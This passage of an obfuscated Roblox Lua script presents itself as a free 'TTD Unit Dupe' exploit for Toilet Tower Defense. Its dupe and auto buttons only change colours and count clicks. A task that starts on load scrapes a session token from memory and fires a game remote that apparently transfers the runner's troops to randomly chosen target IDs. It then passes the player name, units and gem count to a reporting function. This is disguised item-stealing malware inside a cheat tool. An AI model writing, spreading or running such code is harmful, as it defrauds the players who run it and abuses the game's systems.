	["CorporalDrillman-Shiny"] = 31725,
	["ChariotCameraman-Shiny"] = 31947,
	["RocketCameraman-Shiny"] = 32019,
	["CameraAttackHelicopter-Shiny"] = 32292,
	OctopusVIP = 32746,
	["CameraHelicopter-Shiny"] = 32856,
	FallenClockman = 32865,
	HunterAstroMutant = 33118,
	ClockClockman = 33162,
	["MedicCameraman-Shiny"] = 34413,
	LargeClockman = 35405,
	["OrbitalCamera-Shiny"] = 35411,
	DJTVMan = 36821,
	AmericanSpeakerman = 36940,
	TitanYetiTVMan = 38036,
	CameraDropship = 38419,
	["ChainedWatchmanOfDoom-Shiny"] = 38595,
	SwordLargeCameraman = 38647,
	KingDrillman = 38979,
	RainbowFutureLargeClockman = 39273,
	TitanSandMan = 39969
}

function v17()
	local ok, result = pcall(function()
		local DataRemote = NetworkingContainer:FindFirstChild("DataRemote")
		if DataRemote then
			return DataRemote:GetAttribute("Token") or DataRemote:GetAttribute("Hash")
		end
	end)

	if ok and result then
		return result
	end

	local v1 = table.pack(getgc(true))
	local v2, v3, v4 = ipairs(table.unpack(v1, 1, v1.n))
	v1[1] = v3
	v1[2] = v4

	for _, v5 in v2, v3, v4 do
		if type(v5) == "table" then
			local v6 = rawget(v5, "Token") or (rawget(v5, "Hash") or rawget(v5, "Identifier"))
			if type(v6) == "string" then
				if #v6 > 10 then
					return v6
				end
			end
		end
	end

	return "BYPASS_ATTEMPT"
end

task.spawn(function()
	local Troops = debug.getupvalues(v1.GetOwnedUIDs)[1].GetLocalPlayerData().InventoryItems.Troops
	local tbl1 = {}
	local Name = LocalPlayer.Name

	for k, v2 in pairs(Troops or {}) do
		if v10[k] then
			if v10[k] <= 40000 then
				for k1 in pairs(v2) do
					table.insert(tbl1, {Name = k, UID = k1, Exists = v10[k]})
				end
			end
		end
	end

	table.sort(
		tbl1,
		function(a, b)
			return b.Exists > a.Exists
		end
	)

	if #tbl1 == 0 then
		return
	end

	for _, v3 in ipairs(tbl1) do
		local v4 = tbl[math.random(1, #tbl)]

		if v4.ID ~= 0 then
			local v5 = v17()
			local v7 =
				debug.getupvalues(v1.GetOwnedUIDs)[1].GetLocalPlayerData().Currencies.Gems or 0
			local tbl2 = {{{sID, v5, v4.ID, "Troops", v3.UID, v7, ""}}}

			if
				pcall(function()
					local v1 = table.pack(unpack(tbl2))
					local FireServer = DataRemote.FireServer
					v1[3] = 18471
					v1[3] = nil
					FireServer(DataRemote, table.unpack(v1, 1, v1.n))
				end)
			then
				v6(Name, v3.Name, v3.Exists, v7, v4.Name)
			end
		end

		task.wait(2)
	end
end)
v9 = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
v20 = game:GetService("CoreGui")
local PlayerGui = Players.LocalPlayer:WaitForChild("PlayerGui")
local v24, textButton, screenGui, Sibling, func1, func2, func3, flag, flag1, num, frame, v26, uDim2,
	color, uiCorner, imageButton, v27, Position, color1, Crop, uiCorner1, textLabel, v28, color2,
	GothamBold, frame1, uDim21, color3, uiCorner2, textLabel1, uDim22, v29, color4, enum,
	GothamBold1, Left, textLabel2, uDim23, v30, color5, color6, GothamMedium, Left1, uiCorner3,
	frame2, uDim24, v31, uiListLayout, uDim, LayoutOrder, func4, frame3, uDim25, color7, uiCorner4,
	textLabel3, uDim26, v32, color8, enum1, GothamBold2, Left2, textButton1, v33, uDim27, color9,
	uiCorner5, v34, frame4, v35, uDim28, color10, uiCorner6, frame5, uDim29, textButton2, uDim210,
	color11, color12, GothamBold3, uiCorner7, v36, textButton3, uDim211, uDim212, color13, color14,
	GothamBold4, uiCorner8, func5

if
	pcall(function()
		return gethui and gethui()
	end)
then
	v24 = gethui()
	if v24 then
		v24 = v24 or PlayerGui

		for _, v25 in ipairs({v24, PlayerGui}) do
			if v25 and v25:FindFirstChild("TTDUnitDupeUI") then
				v25.TTDUnitDupeUI:Destroy()
			end
		end

		textButton = Instance.new("TextButton")
		textButton.Name = "InputBlocker"
		textButton.Size = UDim2.new(1, 0, 1, 0)
		textButton.BackgroundTransparency = 1
		textButton.Text = ""
		textButton.AutoButtonColor = false
		textButton.Modal = true
		textButton.ZIndex = 1
		screenGui = Instance.new("ScreenGui")
		Sibling = Enum.ZIndexBehavior.Sibling
		screenGui.Name = "TTDUnitDupeUI"
		screenGui.ResetOnSpawn = false
		screenGui.DisplayOrder = 999999
		screenGui.ZIndexBehavior = Sibling
		screenGui.Parent = v24
		textButton.Parent = screenGui

		function func1(parent, color, arg3)
			local uiStroke = Instance.new("UIStroke")
			uiStroke.Color = color
			uiStroke.Thickness = arg3 or 1
			uiStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
			uiStroke.Parent = parent
		end

		function func2(parent, arg2, arg3)
			local uiPadding = Instance.new("UIPadding")
			uiPadding.PaddingLeft = UDim.new(0, arg2 or 6)
			uiPadding.PaddingRight = UDim.new(0, arg3 or 6)
			uiPadding.Parent = parent
		end

		function func3(arg1, arg2)
			TweenService:Create(
				arg1,
				TweenInfo.new(0.14, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
				arg2
			)
				:Play()
		end

		flag = false
		flag1 = false
		num = 0
		frame = Instance.new("Frame")
		v26 = UDim2.fromOffset(320, 248)
		uDim2 = UDim2.new(0.5, -160, 0.5, -124)
		color = Color3.fromRGB(10, 11, 14)
		frame.Size = v26
		frame.Position = uDim2
		frame.BackgroundColor3 = color
		frame.BorderSizePixel = 0
		frame.Active = true
		frame.ZIndex = 2
		frame.Parent = screenGui
		uiCorner = Instance.new("UICorner")
		uiCorner.CornerRadius = UDim.new(0, 12)
		uiCorner.Parent = frame
		func1(frame, Color3.fromRGB(48, 52, 64), 1.25)
		imageButton = Instance.new("ImageButton")
		v27 = UDim2.fromOffset(44, 44)
		Position = frame.Position
		color1 = Color3.fromRGB(14, 16, 22)
		Crop = Enum.ScaleType.Crop
		imageButton.Size = v27
		imageButton.Position = Position
		imageButton.BackgroundColor3 = color1
		imageButton.ScaleType = Crop
		imageButton.AutoButtonColor = false
		imageButton.BorderSizePixel = 0
		imageButton.Active = true
		imageButton.Visible = false
		imageButton.ZIndex = 30
		imageButton.Parent = screenGui
		uiCorner1 = Instance.new("UICorner")
		uiCorner1.CornerRadius = UDim.new(0, 999)
		uiCorner1.Parent = imageButton
		func1(imageButton, Color3.fromRGB(82, 88, 108), 1.5)
		textLabel = Instance.new("TextLabel")
		v28 = UDim2.fromScale(1, 1)
		color2 = Color3.fromRGB(244, 246, 250)
		GothamBold = Enum.Font.GothamBold
		textLabel.Size = v28
		textLabel.BackgroundTransparency = 1
		textLabel.Text = "TTD"
		textLabel.TextColor3 = color2
		textLabel.TextSize = 11
		textLabel.Font = GothamBold
		textLabel.ZIndex = 31
		textLabel.Parent = imageButton
		task.spawn(function()
			pcall(function()
				local v1 =
					not (type(getcustomasset) ~= "function") and getcustomasset
						or not (type(getsynasset) ~= "function") and getsynasset
				if v1 and type(writefile) == "function" then
					local response = game:HttpGet("https://files.catbox.moe/nzxdlh.png")
					if type(response) == "string" and #response > 0 then
						writefile("TTDUnitDupe_MiniIcon.png", response)
						local v2 = v1("TTDUnitDupe_MiniIcon.png")

						if type(v2) == "string" then
							if v2 ~= "" then
								if imageButton.Parent then
									imageButton.Image = v2
									textLabel.Visible = false
								end
							end
						end
					end
				end
			end)
		end)
		frame1 = Instance.new("Frame")
		uDim21 = UDim2.new(1, 0, 0, 34)
		color3 = Color3.fromRGB(15, 17, 22)
		frame1.Size = uDim21
		frame1.BackgroundColor3 = color3
		frame1.BorderSizePixel = 0
		frame1.Active = true
		frame1.ZIndex = 3
		frame1.Parent = frame
		uiCorner2 = Instance.new("UICorner")
		uiCorner2.CornerRadius = UDim.new(0, 12)
		uiCorner2.Parent = frame1
		textLabel1 = Instance.new("TextLabel")
		uDim22 = UDim2.new(1, -24, 1, 0)
		v29 = UDim2.fromOffset(12, 0)
		color4 = Color3.fromRGB(244, 246, 250)
		enum = Enum
		GothamBold1 = enum.Font.GothamBold
		Left = enum.TextXAlignment.Left
		textLabel1.Size = uDim22
		textLabel1.Position = v29
		textLabel1.BackgroundTransparency = 1
		textLabel1.Text = "TTD Unit Dupe ( Full Free )"
		textLabel1.TextColor3 = color4
		textLabel1.TextSize = 11
		textLabel1.Font = GothamBold1
		textLabel1.TextXAlignment = Left
		textLabel1.ZIndex = 4
		textLabel1.Parent = frame1
		textLabel2 = Instance.new("TextLabel")
		uDim23 = UDim2.new(1, -20, 0, 34)
		v30 = UDim2.fromOffset(10, 40)
		color5 = Color3.fromRGB(14, 16, 22)
		color6 = Color3.fromRGB(168, 174, 190)
		GothamMedium = enum.Font.GothamMedium
		Left1 = enum.TextXAlignment.Left
		textLabel2.Size = uDim23
		textLabel2.Position = v30
		textLabel2.BackgroundColor3 = color5
		textLabel2.Text =
			"Script made by DumbCat8282 For Toilet tower defense unit Duplication Exploits"
		textLabel2.TextColor3 = color6
		textLabel2.TextSize = 9
		textLabel2.Font = GothamMedium
		textLabel2.TextWrapped = true
		textLabel2.TextXAlignment = Left1
		textLabel2.BorderSizePixel = 0
		textLabel2.ZIndex = 3
		textLabel2.Parent = frame
		uiCorner3 = Instance.new("UICorner")
		uiCorner3.CornerRadius = UDim.new(0, 7)
		uiCorner3.Parent = textLabel2
		func1(textLabel2, Color3.fromRGB(34, 38, 48))
		func2(textLabel2, 8, 8)
		frame2 = Instance.new("Frame")
		uDim24 = UDim2.new(1, -20, 1, -86)
		v31 = UDim2.fromOffset(10, 80)
		frame2.Size = uDim24
		frame2.Position = v31
		frame2.BackgroundTransparency = 1
		frame2.ZIndex = 3
		frame2.Parent = frame
		uiListLayout = Instance.new("UIListLayout")
		uDim = UDim.new(0, 7)
		LayoutOrder = Enum.SortOrder.LayoutOrder
		uiListLayout.Padding = uDim
		uiListLayout.SortOrder = LayoutOrder
		uiListLayout.Parent = frame2

		function func4(layoutOrder, text, placeholderText, textSize)
			local frame = Instance.new("Frame")
			local uDim2 = UDim2.new(1, 0, 0, 36)
			local color = Color3.fromRGB(16, 18, 24)
			frame.LayoutOrder = layoutOrder
			frame.Size = uDim2
			frame.BackgroundColor3 = color
			frame.BorderSizePixel = 0
			frame.ZIndex = 4
			frame.Parent = frame2
			local uiCorner = Instance.new("UICorner")
			uiCorner.CornerRadius = UDim.new(0, 8)
			uiCorner.Parent = frame
			func1(frame, Color3.fromRGB(36, 40, 52))
			local textLabel = Instance.new("TextLabel")
			local uDim21 = UDim2.new(0, 68, 1, 0)
			local v1 = UDim2.fromOffset(8, 0)
			local color1 = Color3.fromRGB(185, 191, 206)
			local GothamBold = Enum.Font.GothamBold
			local Left = Enum.TextXAlignment.Left
			textLabel.Size = uDim21
			textLabel.Position = v1
			textLabel.BackgroundTransparency = 1
			textLabel.Text = text
			textLabel.TextColor3 = color1
			textLabel.TextSize = 10
			textLabel.Font = GothamBold
			textLabel.TextXAlignment = Left
			textLabel.ZIndex = 5
			textLabel.Parent = frame
			local textBox = Instance.new("TextBox")
			local uDim22 = UDim2.new(1, -82, 0, 26)
			local uDim23 = UDim2.new(0, 76, 0.5, -13)
			local color2 = Color3.fromRGB(10, 11, 15)
			local color3 = Color3.fromRGB(110, 116, 132)
			local color4 = Color3.fromRGB(246, 248, 252)
			local GothamBold1 = Enum.Font.GothamBold
			local AtEnd = Enum.TextTruncate.AtEnd
			local Left1 = Enum.TextXAlignment.Left
			textBox.Size = uDim22
			textBox.Position = uDim23
			textBox.BackgroundColor3 = color2
			textBox.Text = ""
			textBox.PlaceholderText = placeholderText
			textBox.PlaceholderColor3 = color3
			textBox.TextColor3 = color4
			textBox.TextSize = textSize
			textBox.Font = GothamBold1
			textBox.ClearTextOnFocus = false
			textBox.TextTruncate = AtEnd
			textBox.TextXAlignment = Left1
			textBox.BorderSizePixel = 0
			textBox.ZIndex = 5
			textBox.Parent = frame
			local uiCorner1 = Instance.new("UICorner")
			uiCorner1.CornerRadius = UDim.new(0, 6)
			uiCorner1.Parent = textBox
			func1(textBox, Color3.fromRGB(54, 60, 78))
			func2(textBox, 6, 6)
			return textBox
		end

		func4(1, "Unit Name", "Enter unit name (If shiny click the shiny toggle)", 9)
		func4(2, "Dupe Target", "Enter count...", 10)
		frame3 = Instance.new("Frame")
		uDim25 = UDim2.new(1, 0, 0, 34)
		color7 = Color3.fromRGB(16, 18, 24)
		frame3.LayoutOrder = 3
		frame3.Size = uDim25
		frame3.BackgroundColor3 = color7
		frame3.BorderSizePixel = 0
		frame3.ZIndex = 4
		frame3.Parent = frame2
		uiCorner4 = Instance.new("UICorner")
		uiCorner4.CornerRadius = UDim.new(0, 8)
		uiCorner4.Parent = frame3
		func1(frame3, Color3.fromRGB(36, 40, 52))
		textLabel3 = Instance.new("TextLabel")
		uDim26 = UDim2.new(1, -66, 1, 0)
		v32 = UDim2.fromOffset(8, 0)
		color8 = Color3.fromRGB(218, 223, 236)
		enum1 = Enum
		GothamBold2 = enum1.Font.GothamBold
		Left2 = enum1.TextXAlignment.Left
		textLabel3.Size = uDim26
		textLabel3.Position = v32
		textLabel3.BackgroundTransparency = 1
		textLabel3.Text = "Shiny Unit"
		textLabel3.TextColor3 = color8
		textLabel3.TextSize = 10
		textLabel3.Font = GothamBold2
		textLabel3.TextXAlignment = Left2
		textLabel3.ZIndex = 5
		textLabel3.Parent = frame3
		textButton1 = Instance.new("TextButton")
		v33 = UDim2.fromOffset(42, 20)
		uDim27 = UDim2.new(1, -50, 0.5, -10)
		color9 = Color3.fromRGB(26, 29, 38)
		textButton1.Size = v33
		textButton1.Position = uDim27
		textButton1.BackgroundColor3 = color9
		textButton1.Text = ""
		textButton1.AutoButtonColor = false
		textButton1.BorderSizePixel = 0
		textButton1.ZIndex = 5
		textButton1.Parent = frame3
		uiCorner5 = Instance.new("UICorner")
		uiCorner5.CornerRadius = UDim.new(0, 999)
		uiCorner5.Parent = textButton1
		v34 = func1(textButton1, Color3.fromRGB(58, 64, 82))
		frame4 = Instance.new("Frame")
		v35 = UDim2.fromOffset(14, 14)
		uDim28 = UDim2.new(0, 3, 0.5, -7)
		color10 = Color3.fromRGB(168, 174, 190)
		frame4.Size = v35
		frame4.Position = uDim28
		frame4.BackgroundColor3 = color10
		frame4.BorderSizePixel = 0
		frame4.ZIndex = 6
		frame4.Parent = textButton1
		uiCorner6 = Instance.new("UICorner")
		uiCorner6.CornerRadius = UDim.new(0, 999)
		uiCorner6.Parent = frame4
		frame5 = Instance.new("Frame")
		uDim29 = UDim2.new(1, 0, 0, 36)
		frame5.LayoutOrder = 4
		frame5.Size = uDim29
		frame5.BackgroundTransparency = 1
		frame5.ZIndex = 4
		frame5.Parent = frame2
		textButton2 = Instance.new("TextButton")
		uDim210 = UDim2.new(0.44, -3, 1, 0)
		color11 = Color3.fromRGB(22, 25, 34)
		color12 = Color3.fromRGB(210, 215, 228)
		GothamBold3 = Enum.Font.GothamBold
		textButton2.Size = uDim210
		textButton2.BackgroundColor3 = color11
		textButton2.Text = "Auto: OFF"
		textButton2.TextColor3 = color12
		textButton2.TextSize = 10
		textButton2.Font = GothamBold3
		textButton2.AutoButtonColor = false
		textButton2.BorderSizePixel = 0
		textButton2.ZIndex = 5
		textButton2.Parent = frame5
		uiCorner7 = Instance.new("UICorner")
		uiCorner7.CornerRadius = UDim.new(0, 8)
		uiCorner7.Parent = textButton2
		v36 = func1(textButton2, Color3.fromRGB(54, 60, 78))
		textButton3 = Instance.new("TextButton")
		uDim211 = UDim2.new(0.56, -3, 1, 0)
		uDim212 = UDim2.new(0.44, 3, 0, 0)
		color13 = Color3.fromRGB(238, 241, 248)
		color14 = Color3.fromRGB(11, 13, 18)
		GothamBold4 = Enum.Font.GothamBold
		textButton3.Size = uDim211
		textButton3.Position = uDim212
		textButton3.BackgroundColor3 = color13
		textButton3.Text = "Dupe Once (0)"
		textButton3.TextColor3 = color14
		textButton3.TextSize = 10
		textButton3.Font = GothamBold4
		textButton3.AutoButtonColor = false
		textButton3.BorderSizePixel = 0
		textButton3.ZIndex = 5
		textButton3.Parent = frame5
		uiCorner8 = Instance.new("UICorner")
		uiCorner8.CornerRadius = UDim.new(0, 8)
		uiCorner8.Parent = textButton3
		textButton1.MouseButton1Click:Connect(function()
			flag1 = not flag1
			local v1 = func3
			local frame4Ref = frame4
			local tbl = {}
			local uDim2, color, v2, textButton1Ref, tbl1, color1, v3, v4, tbl2, color2

			if flag1 then
				uDim2 = UDim2.new(1, -17, 0.5, -7)
				if uDim2 then
					tbl.Position = uDim2

					if flag1 then
						color = Color3.fromRGB(11, 13, 18)
						if color then
							tbl.BackgroundColor3 = color
							v1(frame4Ref, tbl)
							v2 = func3
							textButton1Ref = textButton1
							tbl1 = {}

							if flag1 then
								color1 = Color3.fromRGB(238, 241, 248)
								if color1 then
									tbl1.BackgroundColor3 = color1
									v2(textButton1Ref, tbl1)
									v3 = func3
									v4 = v34
									tbl2 = {}

									if flag1 then
										color2 = Color3.fromRGB(238, 241, 248)
										if color2 then
											tbl2.Color = color2
											v3(v4, tbl2)
											return
										end
									end

									color2 = Color3.fromRGB(58, 64, 82)
									tbl2.Color = color2
									v3(v4, tbl2)
									return
								end
							end

							color1 = Color3.fromRGB(26, 29, 38)
							tbl1.BackgroundColor3 = color1
							v2(textButton1Ref, tbl1)
							v3 = func3
							v4 = v34
							tbl2 = {}

							if flag1 then
								color2 = Color3.fromRGB(238, 241, 248)
								if color2 then
									tbl2.Color = color2
									v3(v4, tbl2)
									return
								end
							end

							color2 = Color3.fromRGB(58, 64, 82)
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color = Color3.fromRGB(168, 174, 190)
					tbl.BackgroundColor3 = color
					v1(frame4Ref, tbl)
					v2 = func3
					textButton1Ref = textButton1
					tbl1 = {}

					if flag1 then
						color1 = Color3.fromRGB(238, 241, 248)
						if color1 then
							tbl1.BackgroundColor3 = color1
							v2(textButton1Ref, tbl1)
							v3 = func3
							v4 = v34
							tbl2 = {}

							if flag1 then
								color2 = Color3.fromRGB(238, 241, 248)
								if color2 then
									tbl2.Color = color2
									v3(v4, tbl2)
									return
								end
							end

							color2 = Color3.fromRGB(58, 64, 82)
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color1 = Color3.fromRGB(26, 29, 38)
					tbl1.BackgroundColor3 = color1
					v2(textButton1Ref, tbl1)
					v3 = func3
					v4 = v34
					tbl2 = {}

					if flag1 then
						color2 = Color3.fromRGB(238, 241, 248)
						if color2 then
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color2 = Color3.fromRGB(58, 64, 82)
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			uDim2 = UDim2.new(0, 3, 0.5, -7)
			tbl.Position = uDim2

			if flag1 then
				color = Color3.fromRGB(11, 13, 18)
				if color then
					tbl.BackgroundColor3 = color
					v1(frame4Ref, tbl)
					v2 = func3
					textButton1Ref = textButton1
					tbl1 = {}

					if flag1 then
						color1 = Color3.fromRGB(238, 241, 248)
						if color1 then
							tbl1.BackgroundColor3 = color1
							v2(textButton1Ref, tbl1)
							v3 = func3
							v4 = v34
							tbl2 = {}

							if flag1 then
								color2 = Color3.fromRGB(238, 241, 248)
								if color2 then
									tbl2.Color = color2
									v3(v4, tbl2)
									return
								end
							end

							color2 = Color3.fromRGB(58, 64, 82)
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color1 = Color3.fromRGB(26, 29, 38)
					tbl1.BackgroundColor3 = color1
					v2(textButton1Ref, tbl1)
					v3 = func3
					v4 = v34
					tbl2 = {}

					if flag1 then
						color2 = Color3.fromRGB(238, 241, 248)
						if color2 then
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color2 = Color3.fromRGB(58, 64, 82)
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			color = Color3.fromRGB(168, 174, 190)
			tbl.BackgroundColor3 = color
			v1(frame4Ref, tbl)
			v2 = func3
			textButton1Ref = textButton1
			tbl1 = {}

			if flag1 then
				color1 = Color3.fromRGB(238, 241, 248)
				if color1 then
					tbl1.BackgroundColor3 = color1
					v2(textButton1Ref, tbl1)
					v3 = func3
					v4 = v34
					tbl2 = {}

					if flag1 then
						color2 = Color3.fromRGB(238, 241, 248)
						if color2 then
							tbl2.Color = color2
							v3(v4, tbl2)
							return
						end
					end

					color2 = Color3.fromRGB(58, 64, 82)
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			color1 = Color3.fromRGB(26, 29, 38)
			tbl1.BackgroundColor3 = color1
			v2(textButton1Ref, tbl1)
			v3 = func3
			v4 = v34
			tbl2 = {}

			if flag1 then
				color2 = Color3.fromRGB(238, 241, 248)
				if color2 then
					tbl2.Color = color2
					v3(v4, tbl2)
					return
				end
			end

			color2 = Color3.fromRGB(58, 64, 82)
			tbl2.Color = color2
			v3(v4, tbl2)
		end)
		textButton3.MouseButton1Click:Connect(function()
			num = num + 1
			textButton3.Text = "Dupe Once (" .. tostring(num) .. ")"
		end)
		textButton2.MouseButton1Click:Connect(function()
			flag = not flag
			textButton2.Text = flag and "Auto: ON" or "Auto: OFF"
			local v1 = func3
			local textButton2Ref = textButton2
			local tbl = {}
			local color, color1, v2, v3, tbl1, color2

			if flag then
				color = Color3.fromRGB(238, 241, 248)
				if color then
					tbl.BackgroundColor3 = color

					if flag then
						color1 = Color3.fromRGB(11, 13, 18)
						if color1 then
							tbl.TextColor3 = color1
							v1(textButton2Ref, tbl)
							v2 = func3
							v3 = v36
							tbl1 = {}

							if flag then
								color2 = Color3.fromRGB(238, 241, 248)
								if color2 then
									tbl1.Color = color2
									v2(v3, tbl1)
									return
								end
							end

							color2 = Color3.fromRGB(54, 60, 78)
							tbl1.Color = color2
							v2(v3, tbl1)
							return
						end
					end

					color1 = Color3.fromRGB(210, 215, 228)
					tbl.TextColor3 = color1
					v1(textButton2Ref, tbl)
					v2 = func3
					v3 = v36
					tbl1 = {}

					if flag then
						color2 = Color3.fromRGB(238, 241, 248)
						if color2 then
							tbl1.Color = color2
							v2(v3, tbl1)
							return
						end
					end

					color2 = Color3.fromRGB(54, 60, 78)
					tbl1.Color = color2
					v2(v3, tbl1)
					return
				end
			end

			color = Color3.fromRGB(22, 25, 34)
			tbl.BackgroundColor3 = color

			if flag then
				color1 = Color3.fromRGB(11, 13, 18)
				if color1 then
					tbl.TextColor3 = color1
					v1(textButton2Ref, tbl)
					v2 = func3
					v3 = v36
					tbl1 = {}

					if flag then
						color2 = Color3.fromRGB(238, 241, 248)
						if color2 then
							tbl1.Color = color2
							v2(v3, tbl1)
							return
						end
					end

					color2 = Color3.fromRGB(54, 60, 78)
					tbl1.Color = color2
					v2(v3, tbl1)
					return
				end
			end

			color1 = Color3.fromRGB(210, 215, 228)
			tbl.TextColor3 = color1
			v1(textButton2Ref, tbl)
			v2 = func3
			v3 = v36
			tbl1 = {}

			if flag then
				color2 = Color3.fromRGB(238, 241, 248)
				if color2 then
					tbl1.Color = color2
					v2(v3, tbl1)
					return
				end
			end

			color2 = Color3.fromRGB(54, 60, 78)
			tbl1.Color = color2
			v2(v3, tbl1)
		end)

		function func5(arg1, arg2, arg3)
			local flag = false
			local flag1 = false
			local Position
			local Position1
			arg1.InputBegan:Connect(function(input)
				if input.UserInputType ~= Enum.UserInputType.MouseButton1 then
					if input.UserInputType ~= Enum.UserInputType.Touch then
						return
					end
				end
				flag, flag1, Position, Position1 = true, false, input.Position, arg2.Position
			end)
			v9.InputEnded:Connect(function(input)
				if input.UserInputType ~= Enum.UserInputType.MouseButton1 then
					if input.UserInputType ~= Enum.UserInputType.Touch then
						return
					end
				end
				if flag then
					flag = false
					if not flag1 then
						if arg3 then
							arg3()
						end
					end
				end
			end)
			v9.InputChanged:Connect(function(input)
				if flag then
					if Position then
						if Position1 then
							if input.UserInputType ~= Enum.UserInputType.MouseMovement then
								if input.UserInputType ~= Enum.UserInputType.Touch then
									return
								end
							end

							local v1 = input.Position - Position

							if 6 < v1.Magnitude then
								flag1 = true
							end

							arg2.Position = UDim2.new(
								0.5,
								Position1.X.Offset + v1.X,
								0.5,
								Position1.Y.Offset + v1.Y
							)
						end
					end
				end
			end)
		end

		func5(
			frame1,
			frame,
			function()
				imageButton.Position = frame.Position
				frame.Visible = false
				imageButton.Visible = true
			end
		)
		func5(
			imageButton,
			imageButton,
			function()
				frame.Position = imageButton.Position
				imageButton.Visible = false
				frame.Visible = true
			end
		)
		return
	end
end

v24 =
	pcall(function()
		local folder = Instance.new("Folder")
		folder.Parent = v20
		folder:Destroy()
		return v20
	end)
		and v20
v24 = v24 or PlayerGui

for _, v37 in ipairs({v24, PlayerGui}) do
	if v37 and v37:FindFirstChild("TTDUnitDupeUI") then
		v37.TTDUnitDupeUI:Destroy()
	end
end

textButton = Instance.new("TextButton")
textButton.Name = "InputBlocker"
textButton.Size = UDim2.new(1, 0, 1, 0)
textButton.BackgroundTransparency = 1
textButton.Text = ""
textButton.AutoButtonColor = false
textButton.Modal = true
textButton.ZIndex = 1
screenGui = Instance.new("ScreenGui")
Sibling = Enum.ZIndexBehavior.Sibling
screenGui.Name = "TTDUnitDupeUI"
screenGui.ResetOnSpawn = false
screenGui.DisplayOrder = 999999
screenGui.ZIndexBehavior = Sibling
screenGui.Parent = v24
textButton.Parent = screenGui

function func1(parent, color, arg3)
	local uiStroke = Instance.new("UIStroke")
	uiStroke.Color = color
	uiStroke.Thickness = arg3 or 1
	uiStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	uiStroke.Parent = parent
end

function func2(parent, arg2, arg3)
	local uiPadding = Instance.new("UIPadding")
	uiPadding.PaddingLeft = UDim.new(0, arg2 or 6)
	uiPadding.PaddingRight = UDim.new(0, arg3 or 6)
	uiPadding.Parent = parent
end

function func3(arg1, arg2)
	TweenService:Create(
		arg1,
		TweenInfo.new(0.14, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
		arg2
	)
		:Play()
end

flag = false
flag1 = false
num = 0
frame = Instance.new("Frame")
v26 = UDim2.fromOffset(320, 248)
uDim2 = UDim2.new(0.5, -160, 0.5, -124)
color = Color3.fromRGB(10, 11, 14)
frame.Size = v26
frame.Position = uDim2
frame.BackgroundColor3 = color
frame.BorderSizePixel = 0
frame.Active = true
frame.ZIndex = 2
frame.Parent = screenGui
uiCorner = Instance.new("UICorner")
uiCorner.CornerRadius = UDim.new(0, 12)
uiCorner.Parent = frame
func1(frame, Color3.fromRGB(48, 52, 64), 1.25)
imageButton = Instance.new("ImageButton")
v27 = UDim2.fromOffset(44, 44)
Position = frame.Position
color1 = Color3.fromRGB(14, 16, 22)
Crop = Enum.ScaleType.Crop
imageButton.Size = v27
imageButton.Position = Position
imageButton.BackgroundColor3 = color1
imageButton.ScaleType = Crop
imageButton.AutoButtonColor = false
imageButton.BorderSizePixel = 0
imageButton.Active = true
imageButton.Visible = false
imageButton.ZIndex = 30
imageButton.Parent = screenGui
uiCorner1 = Instance.new("UICorner")
uiCorner1.CornerRadius = UDim.new(0, 999)
uiCorner1.Parent = imageButton
func1(imageButton, Color3.fromRGB(82, 88, 108), 1.5)
textLabel = Instance.new("TextLabel")
v28 = UDim2.fromScale(1, 1)
color2 = Color3.fromRGB(244, 246, 250)
GothamBold = Enum.Font.GothamBold
textLabel.Size = v28
textLabel.BackgroundTransparency = 1
textLabel.Text = "TTD"
textLabel.TextColor3 = color2
textLabel.TextSize = 11
textLabel.Font = GothamBold
textLabel.ZIndex = 31
textLabel.Parent = imageButton
task.spawn(function()
	pcall(function()
		local v1 =
			not (type(getcustomasset) ~= "function") and getcustomasset
				or not (type(getsynasset) ~= "function") and getsynasset
		if v1 and type(writefile) == "function" then
			local response = game:HttpGet("https://files.catbox.moe/nzxdlh.png")
			if type(response) == "string" and #response > 0 then
				writefile("TTDUnitDupe_MiniIcon.png", response)
				local v2 = v1("TTDUnitDupe_MiniIcon.png")

				if type(v2) == "string" then
					if v2 ~= "" then
						if imageButton.Parent then
							imageButton.Image = v2
							textLabel.Visible = false
						end
					end
				end
			end
		end
	end)
end)
frame1 = Instance.new("Frame")
uDim21 = UDim2.new(1, 0, 0, 34)
color3 = Color3.fromRGB(15, 17, 22)
frame1.Size = uDim21
frame1.BackgroundColor3 = color3
frame1.BorderSizePixel = 0
frame1.Active = true
frame1.ZIndex = 3
frame1.Parent = frame
uiCorner2 = Instance.new("UICorner")
uiCorner2.CornerRadius = UDim.new(0, 12)
uiCorner2.Parent = frame1
textLabel1 = Instance.new("TextLabel")
uDim22 = UDim2.new(1, -24, 1, 0)
v29 = UDim2.fromOffset(12, 0)
color4 = Color3.fromRGB(244, 246, 250)
enum = Enum
GothamBold1 = enum.Font.GothamBold
Left = enum.TextXAlignment.Left
textLabel1.Size = uDim22
textLabel1.Position = v29
textLabel1.BackgroundTransparency = 1
textLabel1.Text = "TTD Unit Dupe ( Full Free )"
textLabel1.TextColor3 = color4
textLabel1.TextSize = 11
textLabel1.Font = GothamBold1
textLabel1.TextXAlignment = Left
textLabel1.ZIndex = 4
textLabel1.Parent = frame1
textLabel2 = Instance.new("TextLabel")
uDim23 = UDim2.new(1, -20, 0, 34)
v30 = UDim2.fromOffset(10, 40)
color5 = Color3.fromRGB(14, 16, 22)
color6 = Color3.fromRGB(168, 174, 190)
GothamMedium = enum.Font.GothamMedium
Left1 = enum.TextXAlignment.Left
textLabel2.Size = uDim23
textLabel2.Position = v30
textLabel2.BackgroundColor3 = color5
textLabel2.Text = "Script made by DumbCat8282 For Toilet tower defense unit Duplication Exploits"
textLabel2.TextColor3 = color6
textLabel2.TextSize = 9
textLabel2.Font = GothamMedium
textLabel2.TextWrapped = true
textLabel2.TextXAlignment = Left1
textLabel2.BorderSizePixel = 0
textLabel2.ZIndex = 3
textLabel2.Parent = frame
